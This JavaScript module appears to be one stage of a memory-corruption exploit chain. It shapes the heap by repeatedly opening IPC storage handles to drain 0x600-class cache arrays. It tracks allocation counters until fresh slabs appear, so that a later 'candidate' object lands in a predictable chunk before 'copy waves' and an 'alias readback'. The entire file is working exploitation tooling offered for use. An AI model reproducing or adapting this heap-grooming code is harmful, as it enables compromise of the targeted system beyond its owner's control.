import coreRuntime from "../runtime.mjs";
import {log, verboseLog} from "../logger.mjs";
import {formatDrainSummary, formatOpenFootprint, getArrayClassDrainProgress, heapCounterAt, resolveDrainOutcome} from "../log-format.mjs";

const {allocPage, closeHandle, ipcStorageRead, openContentStorageDiagnostic, readAllocationCounters} = coreRuntime;

// ----- 0x600 array-class drain (L3.2) -----

/**
 * Consume free 0x600-class cache arrays until two fresh-slab steps are observed.
 * Every opened handle is transferred to `drainStorages` immediately for cleanup.
 * @param {object} input Drain config, IPC inputs, owned handle array and optional summary callback.
 * @returns {Promise<object>} Structured success or failure result; expected failures do not throw.
 */
export async function runArrayClassDrain({config, drainStorages, onSummary, pktBuf, rootSession}) {
    const deltas = [];
    const observedDeltas = [];
    let stateBefore = null;
    let stateAfter = null;

    const finish = async (result) => {
        let yielded = 0;

        /*
         * An incomplete best-effort or transient drain may leave the candidate without an open
         * slot. Return one handle so the pipeline can continue; strict mode never yields because
         * its caller aborts the attempt and cleanup closes every remaining handle. Held mode
         * also frees the last drain by default, but DRAIN_HOLD_ALL keeps every opened array
         * readable: no dead chunk is left between the drains and the candidate, so a miss
         * cannot hide in a closed drain's freed array.
         */
        const holdAll = config.DRAIN_MODE === "held" && config.DRAIN_HOLD_ALL === true;

        if (!holdAll && (config.DRAIN_MODE === "best-effort" || config.DRAIN_MODE === "transient" ||
            config.DRAIN_MODE === "held") && result.verdict !== "complete" && drainStorages.length > 0) {
            closeHandle(drainStorages.pop());
            yielded = 1;
        }

        const completeResult = {...result, deltas: observedDeltas, yielded};

        if (onSummary) {
            await onSummary(completeResult);
        } else {
            await log(formatDrainSummary(completeResult));
        }

        return completeResult;
    };

    const maxOpens = config.DRAIN_MAX_OPENS;

    /*
     * A scheduled zero means this attempt runs without drains: the candidate takes the free
     * chunk directly, the production geometry. Skip cleanly so the attempt continues instead
     * of failing the count check.
     */
    if (maxOpens === 0) {
        return finish(createDrainResult({mode: config.DRAIN_MODE, ok: true, verdict: "skipped",
            opens: 0, depth: null, slabEvents: 0, stateBefore, stateAfter, candidateChunkIndex: null}));
    }

    let readBuffer = null;

    if (drainModeReadsPerOpen(config.DRAIN_MODE)) {
        readBuffer = allocPage(0x1000);
    }

    if (!Number.isInteger(maxOpens) || maxOpens <= 0) {
        return finish(createDrainResult({mode: config.DRAIN_MODE, ok: false, error: "invalid-max-opens",
            verdict: "invalid-max-opens", opens: 0, depth: null, slabEvents: 0, stateBefore, stateAfter,
            candidateChunkIndex: null}));
    }

    for (let openIndex = 0; openIndex < maxOpens; openIndex++) {
        const before = readAllocationCounters(rootSession, pktBuf);

        if (!before) {
            const progress = getArrayClassDrainProgress(deltas);
            const outcome = resolveDrainOutcome(config.DRAIN_MODE, progress, "counter-unavailable");

            return finish(createDrainResult({mode: config.DRAIN_MODE, ...outcome, error: "counter-unavailable-before-open",
                opens: openIndex, depth: progress.depth, slabEvents: progress.slabEvents, stateBefore, stateAfter,
                candidateChunkIndex: null}));
        }

        if (openIndex === 0) {
            stateBefore = heapCounterAt(before, 3);
        }

        const opens = openIndex + 1;
        const open = openContentStorageDiagnostic(rootSession);
        const storageHandle = open.handle;

        if (storageHandle) {
            drainStorages.push(storageHandle);
        }

        if (!storageHandle) {
            const progress = getArrayClassDrainProgress(deltas);
            const outcome = resolveDrainOutcome(config.DRAIN_MODE, progress, "storage-open-failed");
            const openCount = config.DRAIN_MODE === "best-effort" || config.DRAIN_MODE === "transient"
                ? outcome.opens
                : opens;

            await verboseLog("OPEN: label=drain-" + opens + formatOpenFootprint(before, null));
            return finish(createDrainResult({mode: config.DRAIN_MODE, ...outcome, error: "storage-open-failed",
                opens: openCount, depth: progress.depth, slabEvents: progress.slabEvents, stateBefore, stateAfter,
                candidateChunkIndex: null, openError: {transport: open.transport, result: open.result}}));
        }

        if (drainModeReadsPerOpen(config.DRAIN_MODE)) {
            const read = ipcStorageRead(storageHandle, 0, 16, readBuffer);

            if (!read || read.error !== 0 || read.transport !== 0) {
                await verboseLog("DRAIN: read failed for drain-" + opens + " · transport=" +
                    (read?.transport ?? "unavailable") + " · result=" + (read?.error ?? "unavailable"));
            }
        }

        const after = readAllocationCounters(rootSession, pktBuf);
        await verboseLog("OPEN: label=drain-" + opens + formatOpenFootprint(before, after));

        if (!after) {
            const progress = getArrayClassDrainProgress(deltas);
            const outcome = resolveDrainOutcome(config.DRAIN_MODE, progress, "counter-unavailable");

            return finish(createDrainResult({mode: config.DRAIN_MODE, ...outcome, error: "counter-unavailable-after-open",
                opens, depth: progress.depth, slabEvents: progress.slabEvents, stateBefore, stateAfter,
                candidateChunkIndex: null}));
        }

        stateAfter = heapCounterAt(after, 3);
        const beforeC3 = heapCounterAt(before, 3);
        const afterC3 = heapCounterAt(after, 3);
        const delta = beforeC3 === null || afterC3 === null ? null : afterC3 - beforeC3;

        deltas.push(delta);

        if (delta !== null) {
            const formattedDelta = formatSignedHex(delta);

            if (!observedDeltas.includes(formattedDelta)) {
                observedDeltas.push(formattedDelta);
            }
        }

        const progress = getArrayClassDrainProgress(deltas);

        if (progress.complete) {
            // Chunk indices are one-based: the second signal consumes chunk 1, so the candidate takes chunk 2.
            const outcome = resolveDrainOutcome(config.DRAIN_MODE, progress, null);

            return finish(createDrainResult({mode: config.DRAIN_MODE, ...outcome, error: null, opens: progress.opens,
                depth: progress.depth, slabEvents: progress.slabEvents, stateBefore, stateAfter,
                candidateChunkIndex: progress.candidateChunkIndex}));
        }
    }

    const progress = getArrayClassDrainProgress(deltas);
    const outcome = resolveDrainOutcome(config.DRAIN_MODE, progress, progress.verdict);

    return finish(createDrainResult({mode: config.DRAIN_MODE, ...outcome, error: outcome.verdict, opens: maxOpens,
        depth: progress.depth, slabEvents: progress.slabEvents, stateBefore, stateAfter,
        candidateChunkIndex: null}));
}

/*
 * "transient" and "held" both read every opened storage once, so the 0x600 arrays are actually
 * consumed rather than left lazy. Transient then releases the handles before the copy waves;
 * held keeps them open through the alias readback, which is what a held-state bench needs.
 */
function drainModeReadsPerOpen(mode) {
    return mode === "transient" || mode === "held";
}

function createDrainResult(result) {
    return {
        mode: result.mode,
        ok: result.ok,
        error: result.error,
        verdict: result.verdict,
        opens: result.opens,
        depth: result.depth,
        slabEvents: result.slabEvents,
        stateBefore: result.stateBefore,
        stateAfter: result.stateAfter,
        candidateChunkIndex: result.candidateChunkIndex,
        openError: result.openError,
        yielded: result.yielded ?? 0
    };
}

function formatSignedHex(value) {
    if (value < 0) {
        return "-0x" + (-value).toString(16);
    }

    return "+0x" + value.toString(16);
}
